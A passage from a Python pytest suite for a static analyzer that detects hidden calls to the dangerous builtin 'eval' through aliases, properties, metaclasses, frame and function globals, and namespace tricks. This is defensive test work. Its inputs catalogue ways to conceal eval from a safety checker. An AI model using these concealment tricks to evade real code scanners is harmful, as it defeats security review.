        call = f"{invoker}(change,[1])"
        lazy = source.replace("CALL", call)
        assert "eval" in _analyze_aliases(lazy.replace("VALUE", "eval"))[0]
        assert _analyze_aliases(lazy.replace("VALUE", "len")) == (set(), set())
        for consumer in ("list", "set"):
            used = source.replace("VALUE", "eval").replace("CALL", f"{consumer}({call})")
            assert _analyze_aliases(used) == (set(), set())

    def test_nested_global_write_supersedes_pending_caller_binding(self) -> None:
        source = (
            _GLOBAL_GETTER + "def change():global cb;cb=VALUE\ndef run():\n global cb\n cb=len\n change()\n"
            " return Box().child('1+1')\nrun()"
        )
        _assert_writer_callbacks(source)

    @pytest.mark.parametrize("result", ["h.cb", "[h.cb][0]", "saved[0]"])
    def test_getter_requires_positive_field_provenance(self, result: str) -> None:
        source = (
            f"class Holder:cb=eval\nh=Holder();saved=[h.cb]\nclass Box:\n @property\n def child(self):return {result}\n"
            "class D:\n def __get__(self,obj,cls):return VALUE\nclass Other:cb=D()\n"
            "h=Other();saved=[h.cb]\nBox().child('1')"
        )
        _assert_unknown_callback(source)
        ordinary = source.replace("VALUE", "eval").replace("cb=D()", "cb=len")
        assert _analyze_aliases(ordinary) == (set(), set())

    @pytest.mark.parametrize("writer", ["class_global", "class_nonlocal", "function_nonlocal"])
    def test_completed_body_publishes_current_value_to_declared_owner(self, writer: str) -> None:
        if writer == "function_nonlocal":
            change = "def change(value=len):nonlocal cb;cb=value\nchange(VALUE)"
        else:
            scope = "global" if writer == "class_global" else "nonlocal"
            change = f"class Change:\n {scope} cb\n cb=VALUE"
        source = _GLOBAL_GETTER + f"cb=OTHER\n{change}\nBox().child('1')"
        if writer != "class_global":
            source = "def run():\n" + indent(source, " ") + "\nrun()"
        _assert_writer_callbacks(source, method=writer != "class_global")

    def test_escaped_cell_writer_cannot_replace_a_different_callers_cell(self) -> None:
        source = (
            "def maker():\n cb=eval\n def change():nonlocal cb;cb=len\n return change\nf=maker()\n"
            "def run():\n cb=eval\n class Box:\n  @property\n  def child(self):return cb\n"
            " f()\n Box().child('1')\nrun()"
        )
        assert "eval" in _analyze_aliases(source)[0]

    def test_metaclass_can_override_declared_class_field(self) -> None:
        source = (
            "class Holder: cb=eval\n"
            + _box_getter("Holder.cb")
            + "class Meta(type):\n def __getattribute__(self,key):return OTHER\n"
            "class Other(metaclass=Meta):cb=VALUE\nHolder=Other\nBox().child('1')"
        )
        _assert_unknown_callback(source)
        _assert_unknown_callback(source.replace("metaclass=Meta", "**{'metaclass': Meta}"))
        _assert_writer_callbacks(source.replace("metaclass=Meta", "metaclass=type"))

    def test_published_receiver_keeps_its_attribute_dispatch(self) -> None:
        _assert_writer_callbacks(
            _HOLDER_GETTER + "class Other:\n cb=OTHER\n def __getattribute__(self,name): return VALUE\n"
            "def change():global h;h=Other()\nchange()\nBox().child('1')",
            limits=_UNRESOLVED_PROPERTY,
        )

    def test_frame_namespace_escape_prevents_stale_getter_replay(self) -> None:
        setup = _GLOBAL_GETTER + "cb=len\ndef holder():yield None\ng=holder()\n"
        use = "\nBox().child('1+1')"
        for owner in ("g.gi_frame.f_globals", "getattr(g.gi_frame,'f_globals')"):
            assert _analyze_aliases(setup + f"{owner}['cb']=eval" + use) == (set(), _UNRESOLVED_PROPERTY)
        assert _analyze_aliases(setup + "g.gi_frame.f_code" + use) == (set(), set())

    def test_unbound_attribute_lookup_can_expose_getter_namespace(self) -> None:
        source = (
            _GLOBAL_GETTER + "cb=len\n"
            "ns=object.__getattribute__(Box.child.fget,'__globals__')\nns['cb']=VALUE\nBox().child('1')"
        )
        _assert_unknown_callback(source)

    @pytest.mark.parametrize(
        "builder",
        ["op.attrgetter('__globals__')", "op.methodcaller('__getattribute__', '__globals__')"],
    )
    def test_operator_namespace_accessors_invalidate_only_when_used(self, builder: str) -> None:
        setup = "import operator as op\n" + _GLOBAL_GETTER + f"cb=len\nfn=lambda:None\nread={builder}\n"
        use = "Box().child('1')"
        assert _analyze_aliases(setup + use) == (set(), set())
        assert _analyze_aliases(setup.replace("__globals__", "__name__") + "read(fn)\n" + use) == (set(), set())
        for call in (f"{builder}(fn)", "[read][0](fn)", "op.call(read, fn)", "read.__call__(fn)"):
            assert _analyze_aliases(setup + f"{call}['cb']=eval\n" + use) == (set(), _UNRESOLVED_PROPERTY)

    def test_module_writer_reads_module_value_without_caller_shadow(self) -> None:
        _assert_writer_callbacks(
            "value=VALUE\ncb=len\ndef change():global cb;cb=value\ndef run(value):change();return cb('1+1')\nrun(OTHER)"
        )

    @pytest.mark.parametrize("early", [False, True])
    def test_item_writer_uses_module_container_despite_caller_shadow(self, early: bool) -> None:
        writer = "def change():q[0]=VALUE\n"
        setup = "q=[eval]\n" + _box_getter("q[0]")
        prefix = writer + setup if early else setup + writer
        _assert_writer_callbacks(
            prefix + "q[0]=OTHER\ndef run(q):change();return Box().child('0')\nrun([len])", method=True
        )

    @pytest.mark.parametrize("marker", ["cb: change()", "class C: marker: change() = 1"])
    def test_variable_annotation_may_write_a_live_getter_global(self, marker: str) -> None:
        source = "cb = len\n" + _box_getter("cb") + f"def change(): global cb; cb = eval\n{marker}\nBox().child('1+1')"
        assert _analyze_aliases(source) == ({"eval"}, set())
        assert _analyze_aliases(source.replace("cb = eval", "cb = len")) == (set(), set())
        assert _analyze_aliases("from __future__ import annotations\n" + source) == (set(), set())
        assert _analyze_aliases(source.replace(marker, "def f(): marker: change()\nf()")) == (set(), set())

    @pytest.mark.parametrize("signature", ["() -> reset()", "(item: reset())"])
    def test_deferred_function_annotations_cannot_reset_getter(self, signature: str) -> None:
        _assert_writer_callbacks(
            "from __future__ import annotations\n"
            + _GLOBAL_GETTER
            + f"cb=VALUE\ndef reset():global cb;cb=len\ndef unused{signature}:pass\nBox().child('0')"
        )

    @pytest.mark.parametrize("operand", ["change()", "ValueError from change()"])
    def test_raise_operands_can_write_a_handler_getter_global(self, operand: str) -> None:
        _assert_writer_callbacks(
            "cb = len\n" + _box_getter("cb") + f"def change(): global cb; cb = VALUE; return 1\n"
            f"try: raise {operand}\nexcept TypeError: Box().child('1+1')"
        )

    @pytest.mark.parametrize("rest", ["", ", reset()"])
    def test_return_operand_can_write_a_handler_getter_global(self, rest: str) -> None:
        _assert_writer_callbacks(
            _GLOBAL_GETTER + "cb=len\ndef change():global cb;cb=VALUE\ndef reset():global cb;cb=len\n"
            f"def run():\n try:return (change(), 1/0{rest})[0]\n except ZeroDivisionError:Box().child('0')\nrun()"
        )

    @pytest.mark.parametrize("effect", ["marker: change(0)", "try: raise change(1/0)\nexcept ZeroDivisionError: pass"])
    def test_skipped_writer_cannot_shadow_a_live_getter_builtin(self, effect: str) -> None:
        source = _box_getter("eval") + f"def change(_): global eval; eval = len\n{effect}\nBox().child('1+1')"
        assert _analyze_aliases(source) == ({"eval"}, set())
        assert _analyze_aliases("eval = len\n" + source) == (set(), set())

    def test_free_container_and_replacement_use_same_scope(self) -> None:
        _assert_writer_callbacks(
            "q=[eval];value=VALUE\ndef change():q[0]=value\ndef f(q,value):change()\nf([len],len)\nq[0]('1')"
        )

    @pytest.mark.parametrize("body", ["", "scratch=[None];scratch[0]=None;", "scratch[0]=None;"])
    def test_free_item_writes_leave_other_caller_fields_visible(self, body: str) -> None:
        source = (
            f"class H:cb=len\nq=H();scratch=[None]\ndef read():{body}return q.cb('1+1')\n"
            "def f(q):q.cb=VALUE;return read()\nanswer=f(q)"
        )
        _assert_writer_callbacks(source)

    @pytest.mark.parametrize("call", ["change(Fake())", "change(value=Fake())", "saved=Fake();change(saved)"])
    def test_published_argument_cannot_hide_custom_lookup(self, call: str) -> None:
        source = (
            _HOLDER_GETTER
            + f"class Fake:\n cb=OTHER\n HOOK\ndef change(value):global h;h=value\n{call}\nBox().child('0')"
        )
        _assert_unknown_callback(source.replace("HOOK", "def __getattribute__(self,key):return VALUE"))
        assert _analyze_aliases(source.replace("OTHER", "len").replace("HOOK", "pass")) == (set(), set())

    @pytest.mark.parametrize("signature", ["callback=value", "*, callback=value"])
    @pytest.mark.parametrize(
        "value,read", [("", "callback"), ("lambda:", "callback()"), ("lambda:builtins.", "callback()")]
    )
    def test_ordinary_writer_uses_definition_time_default(self, signature: str, value: str, read: str) -> None:
        _assert_writer_callbacks(
            f"import builtins\nvalue={value}VALUE\ncb=len\ndef change({signature}):global cb;cb={read}\n"
            f"value={value}OTHER\nchange()\ncb('0')"
        )

    @pytest.mark.parametrize("args", ["cb=v, unused=(v:=len)", "{'cb':v,'unused':(v:=len)}", "v=len, cb=v"])
    def test_namespace_update_captures_values_before_later_writes(self, args: str) -> None:
        _assert_writer_callbacks(_GLOBAL_GETTER + f"cb=len;v=VALUE;globals().update({args});Box().child('0')")

    @pytest.mark.parametrize("args", ["{'cb':OTHER},0", "cb=OTHER,**{'cb':OTHER}"])
    def test_invalid_namespace_update_preserves_getter(self, args: str) -> None:
        setup = _GLOBAL_GETTER.replace("eval", "VALUE")
        _assert_writer_callbacks(setup + f"try:globals().update({args})\nfinally:Box().child('0')")

    def test_namespace_update_preserves_selected_receivers(self) -> None:
        source = _GLOBAL_GETTER + "cb=len;ns=globals();ns.update(cb=eval,x=(ns:={}))\nBox().child('0')"
        assert _analyze_aliases(source) == (set(), _UNRESOLVED_PROPERTY)
        setup = _box_getter("len") + _box_getter("eval", name="Other")
        swap = setup + "globals().update(**{'Other':Box,'Box':Other})\nBox().child('0')"
        assert _analyze_aliases(swap) == (set(), _UNRESOLVED_PROPERTY)

    @pytest.mark.parametrize("owner", ["h=Holder();h.cb=len", "class Sub(Holder):cb=len\nh=Sub"])
    @pytest.mark.parametrize("delete", ["del h.cb", "delattr(h,'cb')"])
    def test_deleting_a_field_can_reveal_a_callback(self, owner: str, delete: str) -> None:
        setup = f"class Holder:\n cb=eval\n def __init__(self):pass\n{owner}\n" + _box_getter("h.cb")
        read = "\nBox().child('0')"
        assert _analyze_aliases(setup + delete + read) == (set(), _UNRESOLVED_PROPERTY)
        assert _analyze_aliases(setup + "def unused(): " + delete + read) == (set(), set())

    def test_getter_observes_callback_written_through_an_instance_alias(self) -> None:
        setup = "class Holder:\n cb=eval\n def __init__(self):pass\nh=Holder()\n" + _box_getter("h.cb")
        _assert_writer_callbacks(setup + "h.cb=OTHER\nalias=h\nalias.cb=VALUE\nBox().child('0')")
        assert _analyze_aliases(setup + "h.cb=len\nalias=Holder()\nalias.cb=eval\nBox().child('0')") == (set(), set())
        detached = (
            setup + "h.cb=eval\nalias=h\ng=globals();g.copy()['g']['alias']=Holder()\nalias.cb=len\nBox().child('0')"
        )
        assert "eval" in _analyze_aliases(detached)[0]

    def test_nested_writer_reads_its_captured_value(self) -> None:
        _assert_writer_callbacks(
            "def outer():\n value=VALUE\n cb=len\n def change():nonlocal cb;cb=value\n"
            " def run(value):change();return cb('1+1')\n return run(OTHER)\nouter()"
        )

    @pytest.mark.parametrize(
        "owner",
        ["[globals()][0]", "ns=(globals(),)[-1];ns", "[(g:=globals())][0]", "g=globals();[g,(g:={})][0]"],
    )
    def test_selected_namespace_slot_keeps_module_identity(self, owner: str) -> None:
        _assert_writer_callbacks(_GLOBAL_GETTER + f"cb=len\n{owner}['cb']=VALUE\nBox().child('1')")

    def test_copying_a_possible_namespace_cannot_erase_a_known_callback(self) -> None:
        source = _GLOBAL_GETTER + "if flag:g=globals()\nelse:g={}\n[(h:=g)][0]['cb']=len\nBox().child('1')"
        assert _analyze_aliases(source) == ({"eval"}, _UNRESOLVED_PROPERTY)

    @pytest.mark.parametrize(
        "alias",
        [
            "globals() if True else {}",
            "True and g",
            "g['g']",
            "g.get('g')",
            "g[['g'][0]]",
            "g.get('g'.lower())",
            "g.copy()['g']",
            "dict(g)['g']",
            "(lambda:g)()",
        ],
    )
    def test_opaque_rebinding_invalidates_the_selected_namespace(self, alias: str) -> None:
        source = (
            _GLOBAL_GETTER + f"g=globals()\nother={alias}\nother['g']={{}}\n[(x:=g)][0]['cb']=len\nBox().child('1')"
        )
        assert _analyze_aliases(source) == ({"eval"}, _UNRESOLVED_PROPERTY)

    @pytest.mark.parametrize(
        "store",
        [
            "class C:g=ns\nC.g",
            "class C:pass\nc=C();c.g=ns;c.g",
            "ns['g']=ns;g",
            "import warnings; g=vars(warnings.sys.modules[__name__]);g",
        ],
    )
    def test_untracked_namespace_store_prevents_getter_replay(self, store: str) -> None:
        setup = _GLOBAL_GETTER + "cb=len\nns=globals()\n"
        _assert_unknown_callback(setup + f"{store}['cb']=VALUE\nBox().child('1')")

    def test_class_deletion_obeys_global_declaration(self) -> None:
        source = _box_getter("eval") + "eval=len\nclass Change:\n SCOPE\n del eval\nBox().child('1')"
        assert _analyze_aliases(source.replace("SCOPE", "global eval")) == ({"eval"}, set())
        assert _analyze_aliases(source.replace("SCOPE", "eval=len")) == (set(), set())

    def test_awaiting_writer_publishes_its_effects(self) -> None:
        source = (
            _GLOBAL_GETTER
            + "async def change():global cb;cb=VALUE\nasync def run():\n await change()\n Box().child('1')"
        )
        assert "eval" in _analyze_aliases(source.replace("VALUE", "eval"))[0]
        assert _analyze_aliases(source.replace("VALUE", "len")) == (set(), set())

    @pytest.mark.parametrize(
        "call",
        [
            "(change if True else len)()",
            "(True and change)()",
            "(False or change)()",
            "(writer := change)()",
            "[change][0]()",
            "globals()['change']()",
            "locals()['change']()",
            "vars()['change']()",
            "ns=vars(); saved=ns.get('change'); saved()",
            "[globals()][0]['change']()",
            "fn=change;fn()",
            "change.__call__()",
            "fn=change.__call__;fn()",
        ],
    )
    def test_indirect_global_writes_reach_property(self, call: str) -> None:
        source = _GLOBAL_GETTER + f"def change():global cb;cb=VALUE\ncb=len\n{call}\nBox().child('1')"
        _assert_writer_callbacks(source)

    @pytest.mark.parametrize(
        "call",
        [
            "def run():\n change=noop\n locals()['change']()\nrun()",
            "class C:change=noop; vars()['change']()",
            "class C:change=noop\nvars(C)['change']()",
            "locals=lambda:{'change':noop}; locals()['change']()",
        ],
    )
    def test_other_namespaces_do_not_select_global_writer(self, call: str) -> None:
        source = f"cb=eval\ndef change():global cb;cb=len\ndef noop():pass\n{call}\ncb('1')"
        assert _analyze_aliases(source) == ({"eval"}, set())

    @pytest.mark.parametrize(
        "call",
        [
            "ns=locals();ns['change']=noop;ns['change']()",
            "g=[globals];g[0]()['change']=noop;vars()['change']()",
            "g=globals();g.copy()['g']['change']=noop;f=g.get('change');f()",
            "g=globals();dict(g)['g']['change']=noop;[g][0]['change']()",
            "class C:lookup=globals\nC.lookup()['change']=noop;vars()['change']()",
            "lookup=vars\nif flag:lookup=lambda:{'change':noop}\nlookup()['change']()",
        ],
    )
    def test_rebound_namespace_writer_cannot_clear_callback(self, call: str) -> None:
        source = f"cb=eval\ndef change():global cb;cb=len\ndef noop():pass\n{call}\ncb('1')"
        assert _analyze_aliases(source) == ({"eval"}, _UNRESOLVED_PROPERTY)
        slots = source.replace("cb=eval", "cb=[eval]").replace("global cb;cb=len", "cb[0]=len")
        assert _analyze_aliases(slots.replace("cb('1')", "cb[0]('1')")) == ({"eval"}, _UNRESOLVED_PROPERTY)

    @pytest.mark.parametrize(
        ("call", "body"),
        [
            ("b.change()", "global cb;cb=len"),
            ("f=b.change;f()", "global cb;cb=len"),
            ("C().change()", "global cb;cb=len"),
            ("b.change()", "reset()"),
        ],
    )
    def test_custom_lookup_cannot_select_declared_reset(self, call: str, body: str) -> None:
        source = (
            _GLOBAL_GETTER
            + f"def reset():global cb;cb=len\nclass C:\n def __init__(self):pass\n def change(self):{body}\n"
            f" def __getattribute__(self,key):return ROUTE\nb=C()\n{call}\nBox().child('1')"
        )
        assert _analyze_aliases(source.replace("ROUTE", "lambda:None")) == ({"eval"}, _UNRESOLVED_PROPERTY)
        assert _analyze_aliases(source.replace("ROUTE", "object.__getattribute__(self,key)")) == (set(), set())

    @pytest.mark.parametrize("write", ["if flag:cb=len", "if flag:del cb"])
    def test_indefinite_write_cannot_erase_original_callback(self, write: str) -> None:
        source = f"cb=eval\ndef f():\n global cb\n {write}\nflag=False\n[f][0]()\ncb('1')"
        assert "eval" in _analyze_aliases(source)[0]
        dormant = "cb=eval\ndef f():global cb;cb=len\ndef dormant():[f][0]()\ncb('1')"
        assert _analyze_aliases(dormant)[0] == {"eval"}

    def test_alternative_deferred_callee_preserves_synchronous_effects(self) -> None:
        source = (
            "cb=len\ndef change():global cb;cb=VALUE\nasync def later():pass\n"
            "if bool('yes'):f=change\nelse:f=later\nf()\ncb('1')"
        )
        _assert_writer_callbacks(source)

    def test_deferred_reads_cannot_rely_on_creation_time_globals(self) -> None:
        source = "eval=len\ndef f():yield eval('1+1')\ng=f()\n{}\nnext(g)\neval=len"
        assert _analyze_aliases(source.format("eval=len")) == (set(), set())
        assert _analyze_aliases(source.format("del eval")) == (set(), _UNRESOLVED_PROPERTY)

    def test_getter_operator_cannot_establish_a_callback(self) -> None:
        source = (
            "q=[eval]\nclass Box:\n @property\n def child(self):return (q+[])[0]\n"
            "class Fake:\n def __add__(self,other):return [VALUE]\nq=Fake()\nBox().child('1+1')"
        )
        _assert_unknown_callback(source)
        safe = "class C:\n x=1\n @property\n def width(self):return self.x*2\nC().width"
        assert _analyze_aliases(safe) == (set(), set())

    def test_nested_hook_does_not_establish_the_enclosing_expression_result(self) -> None:
        source = (
            "q=[eval]\nclass Box:\n @property\n def child(self):return q[0] if enabled else len\n"
            "class Fake:\n def __getitem__(self,key):return eval\nq=Fake()\nBox().child('1')"
        )
        assert "jit_unresolved_property" in _analyze_aliases(source)[1]

    @pytest.mark.parametrize(
        ("param", "write"),
        [
            ("arg=len", "saved.__defaults__=(VALUE,)"),
            ("*,arg=len", "setattr(saved,'__kwdefaults__',{'arg':VALUE})"),
            ("arg=len", "saved.__code__=replacement.__code__"),
            ("*,arg=len", "getattr(saved,'__kwdefaults__')['arg']=VALUE"),
        ],
    )
    def test_function_metadata_change_invalidates_aliased_writer(self, param: str, write: str) -> None:
        source = (
            _GLOBAL_GETTER + f"def writer({param}):global cb;cb=arg\ndef replacement(arg):global cb;cb=VALUE\n"
            f"saved=writer\n{write}\ncb=len\nwriter()\nBox().child('1')"
        )
        _assert_unknown_callback(source)

    def test_property_cell_escape_preserves_live_binding_without_trusting_it(self) -> None:
        setup = "def outer():\n" + indent(_GLOBAL_GETTER, " ")
        read = "\n return Box().child('1')\nouter()"
        cell = "Box.child.fget.__closure__[0]"
        _assert_unknown_callback(f"{setup} cb=len;{cell}.cell_contents=VALUE{read}")
        assert _analyze_aliases(f"{setup} saved={cell}{read}") == ({"eval"}, _UNRESOLVED_PROPERTY)

    @pytest.mark.parametrize("args", ["None, globals()", "None, ns=ns", "*(None, ns)", "ns=vars(), _=None"])
    def test_single_module_dictionary_store_updates_getter(self, args: str) -> None:
        _assert_writer_callbacks(_NAMESPACE_WRITER + f"change({args})\nBox().child('1')")

    @pytest.mark.parametrize(
        "mutation",
        [
            "if flag: ns={}\nalias=ns; ns=alias",
            "if flag: change=unknown",
            "g = True and globals(); g['change']=other",
            "class C: g=globals\nC.g()['len']=eval",
            "change.__code__=other.__code__",
            "len=eval",
            "__builtins__={'len':eval}\ndef change(_,ns):ns['cb']=len",
            "def change(_,ns): ns['cb']=len; other(_, ns)",
        ],
    )
    def test_uncertain_namespace_writer_cannot_establish_replacement(self, mutation: str) -> None:
        source = (
            _GLOBAL_GETTER + "def other(_,ns):ns['cb']=eval\ndef change(_,ns):ns['cb']=len\n"
            f"ns=globals()\n{mutation}\nchange(None,ns)\nBox().child('1')"
        )
        assert "jit_unresolved_property" in _analyze_aliases(source)[1]

    @pytest.mark.parametrize("args", ["None, **{'ns': ns}", "*packed", "(len:=eval), ns"])
    def test_escaped_namespace_arguments_prevent_unsupported_getter_replay(self, args: str) -> None:
        packed = "packed=(None, ns)\n" if args == "*packed" else ""
        _assert_unknown_callback(_NAMESPACE_WRITER + packed + f"change({args})\nBox().child('1')")

    def test_constructor_writing_getters_nonlocal_cell(self) -> None:
        source = (
            "def outer():\n cb=eval\n class Box:\n  def __init__(self): nonlocal cb; cb=VALUE\n"
            "  @property\n  def child(self):return cb\n cb=len\n return Box().child('1')\nouter()"
        )
        _assert_writer_callbacks(source, unresolved=True, method=True)

    @pytest.mark.parametrize(
        ("param", "replacement"),
        [
            ("callbacks=q", "__defaults__=([VALUE],)"),
            ("callbacks=q", "__setattr__('__defaults__',([VALUE],))"),
            ("*, callbacks=q", "__kwdefaults__={'callbacks':[VALUE]}"),
        ],
    )
    def test_replaced_getter_defaults_detach_the_previous_container(self, param: str, replacement: str) -> None:
        setup = f"q=[eval]\nclass Box:\n @property\n def child(self, {param}):return callbacks[0]\nq[0]=len\n"
        source = f"{setup}Box.child.fget.{replacement}\nBox().child('1')"
        _assert_writer_callbacks(source)
        for prefix in ("if flag: Box.child.fget.", "getter=Box.child.fget;getter."):
            changed = source.replace("VALUE", "eval").replace("Box.child.fget.", prefix)
            assert _analyze_aliases(changed)[1] == _UNRESOLVED_PROPERTY

    def test_constructor_global_writes_invalidate_getter_until_definite_assignment(self) -> None:
        setup = "cb=VALUE\nclass Box:\n def __init__(self):global cb;cb=VALUE\n"
        setup += " @property\n def child(self):return cb\ncb=OTHER\n"
        _assert_writer_callbacks(setup + "Box().child('1')", limits=_UNRESOLVED_PROPERTY)
        for program, _ in _callback_variants(setup):
            assert _analyze_aliases(program + "box=Box();cb=len;box.child('1')") == (set(), set())

    def test_scalar_descriptor_distinguishes_metadata_and_getter_changes(self) -> None:
        setup = _SCALAR_DESCRIPTOR + "ns = globals(); ns['property'] = Descriptor\n" + _box_getter("len")
        call = "; Box().child('1+1')"
        assert _analyze_aliases(setup + "Box.version = 1; [Box][0].version = 2" + call) == (set(), set())
        assert _analyze_aliases(setup + "Descriptor.__get__ = lambda *args: eval" + call)[1] == _UNRESOLVED_PROPERTY

    @pytest.mark.parametrize("owner", ["Box", "globals()['Box']", "[Box][0]", "names = [Box]; names[0]"])
    def test_unresolved_replacement_is_visible_on_new_instances(self, owner: str) -> None:
        for result, call in (("q", "Box().child[0] = eval; q[0]('1+1')"), ("eval", "Box().child('1+1')")):
            source = _box_getter("len") + f"{owner}.child = property(lambda self: {result}); {call}"
            if result == "q":
                source = "q = [len]\n" + source
            assert _analyze_aliases(source)[1] == _UNRESOLVED_PROPERTY

    @pytest.mark.parametrize(
        ("setup", "decorator"),
        [
            ("original = property; b.__setattr__('property', Descriptor)", "original"),
            (
                "original = property; b.__setattr__('property', Descriptor); setattr(b, 'property', original)",
                "b.property",
            ),
            ("ns['property'] = Descriptor; del ns['property']", "property"),
            ("ns['property'] = Descriptor; ns.pop('property')", "property"),
        ],
    )
    def test_restored_builtin_decorator_reads_original_property(self, setup: str, decorator: str) -> None:
        setup = _LIST_DESCRIPTOR + f"ns = globals(); import builtins as b; {setup}\n" + _box_getter("q", decorator)
        assert _analyze_aliases(setup + "q = [len]; Box().child[0] = eval; q[0]('1+1')") == ({"eval"}, set())

    @pytest.mark.parametrize("mutation", ["Box.child = [len]", "len.__self__.property = lambda fn: fn"])
    def test_unused_descriptor_mutation_leaves_live_getters_intact(self, mutation: str) -> None:
        unused = f"def unused(): {mutation}\n"
        getter = _box_getter("q")
        setup = getter + unused if mutation.startswith("Box") else unused + getter
        assert _analyze_aliases(setup + "q = [len]; Box().child[0] = eval; q[0]('0')") == ({"eval"}, set())

    @pytest.mark.parametrize(
        "definition",
        [
            "class Box:\n    slots = Descriptor()",
            "class Base:\n    slots = Descriptor()\nAlias = Base\nclass Box(Alias):",
        ],
    )
    def test_opaque_class_field_can_intercept_constructor_write(self, definition: str) -> None:
        setup = (
            "class Descriptor:\n    def __get__(self, obj, cls): return [len]\n"
            "    def __set__(self, obj, value): pass\n"
            f"{definition}\n    def __init__(self, slots): self.slots = slots\n"
            "    @property\n    def child(self): return self.slots\n"
        )
        _assert_writer_callbacks(
            setup + "q = [VALUE]; box = Box(q); box.child[0] = OTHER; q[0]('0')", limits=_UNRESOLVED_PROPERTY
        )

    def test_inferred_append_keeps_original_and_new_child(self) -> None:
        setup = "leaf = [len]; q = [[leaf]]; r = list.__getitem__(q, 0); r.append([eval]); "
        for call, expected in (
            ("q[0][0][0]('0')", set()),
            ("q[0][1][0]('0')", {"eval"}),
            ("leaf[0] = eval; q[0][0][0]('0')", {"eval"}),
        ):
            assert _analyze_aliases(setup + call) == (expected, set())

    @pytest.mark.parametrize(
        "definition",
        [
            "def replace(): globals().__setitem__('list', tuple)",
            "replace = lambda: globals().__setitem__('list', tuple)",
        ],
    )
    def test_unused_namespace_mutation_preserves_descriptor(self, definition: str) -> None:
        for called in (False, True):
            program = f"{definition}\n{'replace()' if called else ''}\nq = [[eval]]; list.__getitem__(q, 0)[0]('0')"
            expected = (set(), {"jit_indirect_getitem"}) if called else ({"eval"}, set())
            assert _analyze_aliases(program) == expected

    def test_unused_property_read_does_not_affect_later_writes(self) -> None:
        source = _box_getter("q") + "q = [eval]; box = Box()\ndef unused(): return box.child\nq[0] = len; q[0]('0')"
        assert _analyze_aliases(source) == (set(), set())

    @pytest.mark.parametrize("write", ["r[0] = [len]", "r.clear()", "r[:1] = []", "r.pop(0)", "r *= 0"])
    def test_inferred_reshape_preserves_live_descendants(self, write: str) -> None:
        source = _box_getter("q") + f"p = [len]; q = [p]; p[0] = eval; r = Box().child; {write}; q[0][0]('0')"
        assert _analyze_aliases(source) == ({"eval"}, {"jit_inferred_alias_write"})

    def test_mapping_get_captures_receiver_and_key_before_default(self) -> None:
        setup = "p = [eval, len]; q = {'run': p}; k = 'run'; dict.get(q, k, (q := {(k := 'pad'): []})).reverse()"
        _assert_reversed_pair(setup, "p")

    @pytest.mark.parametrize(
        "read",
        [
            "(q if True else d).get('run', (q := replacement))",
            "dict.get(d if False else q, 'run', (q := replacement))",
        ],
    )
    def test_conditional_get_retains_receiver_before_rebinding(self, read: str) -> None:
        setup = "d = {'run': [OTHER, VALUE]}; q = d.copy(); replacement = {'run': [VALUE, OTHER]}"
        for name in ("d", "q"):
            _assert_writer_callbacks(f"{setup}; {read}.reverse(); {name}['run'][0]('0')")

    @pytest.mark.parametrize("read", ["q.get('absent', p)", "dict.get(q, 'absent', p)", "q.setdefault('absent', p)"])
    def test_missing_mapping_key_returns_live_default(self, read: str) -> None:
        setup = f"p = [eval, len]; d = {{'run': p}}; q = d.copy(); {read}.reverse()"
        _assert_reversed_pair(setup, "q['run']")

    @pytest.mark.parametrize(
        "source", ["{unknown: len}", "{}; d[unknown] = len", "{**unknown}", "{'a': len, 'b': len, 'run': len}"]
    )
    def test_ambiguous_or_truncated_mapping_does_not_prove_absence(
        self, source: str, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 2)
        program = f"d = {source}; q = d.copy(); q.get('run', eval)('0')"
        assert _analyze_aliases(program) == (set(), {"jit_sequence_work_limit"})

    @pytest.mark.parametrize("method", ["get", "setdefault"])
    def test_mapping_accessor_without_child_keeps_scalar_and_default(self, method: str) -> None:
        setup = "d = {'run': len, 'child': [eval]}; q = d.copy()"
        for key in ("run", "missing"):
            program = f"{setup}; q.{method}('{key}', eval)('0')"
            assert _analyze_aliases(program) == ({"eval"} if key == "missing" else set(), set())

    def test_popped_mapping_child_remains_live(self) -> None:
        setup = "p = [eval, len]; d = {'run': len, 'last': p}; q = d.copy(); q['run'] = [len]; pair = q.popitem()"
        _assert_reversed_pair(setup + "; pair[1].reverse()", "p")

    def test_popitem_on_truncated_mapping_keeps_known_callback(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(_DangerousBuiltinCallVisitor, "_MAX_SEQUENCE_ENTRIES", 2)
        program = "q = {'first': len, 'run': eval, 'last': len}; q.popitem(); q['run']('0')"
        assert _analyze_aliases(program) == ({"eval"}, {"jit_sequence_work_limit"})

    def test_mapping_init_and_setdefault_keep_existing_keys(self) -> None:
        _assert_writer_callbacks(
            "d = {'run': VALUE}; q = d.copy(); q.__init__(pad=OTHER); q.setdefault('run', OTHER); q['run']('0')"
        )

    @pytest.mark.parametrize(
        "write",
        [
            "q[0].update(unknown)",
            "q[0][unknown] = len",
            "q[0].pop(unknown)",
            "q[0].__init__(unknown)",
            "dict.__ior__(q[0], unknown)",
            "q[0].__setitem__(*unknown)",
            "write = q[0].__init__; write(run=len)",
            "getattr(q[0], 'update')(run=len)",
        ],
    )
    def test_uncertain_nested_copy_writes_drop_stale_callbacks(self, write: str) -> None:
        program = f"d = {{'run': eval}}; q = [d.copy()]; {write}; q[0]['run']('0')"
        assert _analyze_aliases(program) == (set(), {"jit_sequence_work_limit"})

    @pytest.mark.parametrize("setup", ["q = dict(run=p)", "q = {k: p for k in ['run', 'pad']}"])
    def test_constructed_mappings_share_named_lists(self, setup: str) -> None:
        _assert_reversed_pair(f"p = [eval, len]; {setup}; q['run'].reverse()", "p")

    @pytest.mark.parametrize(
        "setup",
        [
            "q = {'run': p.copy()}; q.pop(key)",
            "q = dict({'run': p.copy(), key: None})",
            "q = dict({'run': p.copy()}, **unknown)",
            "q = {k: p.copy() for k in ['run', key]}",
        ],
    )
    def test_uncertain_mapping_children_do_not_keep_stale_positions(self, setup: str) -> None:
        program = f"p = [eval, len]; {setup}; q['run'].reverse(); q['run'][0]('0')"
        assert _analyze_aliases(program) == (set(), {"jit_sequence_work_limit"})

    @pytest.mark.parametrize("update", ["q.update(unknown)", "q.update({k: p})"])
    def test_unresolved_mapping_update_drops_stale_positions(self, update: str) -> None:
        program = f"p = [eval, len]; q = {{'x': p.copy()}}; {update}; q['x'].reverse(); q['x'][0]('0')"
        assert _analyze_aliases(program) == (set(), {"jit_sequence_work_limit"})

    @pytest.mark.parametrize("write", ["del q[0][key()]", "q[0][key()] = other"])
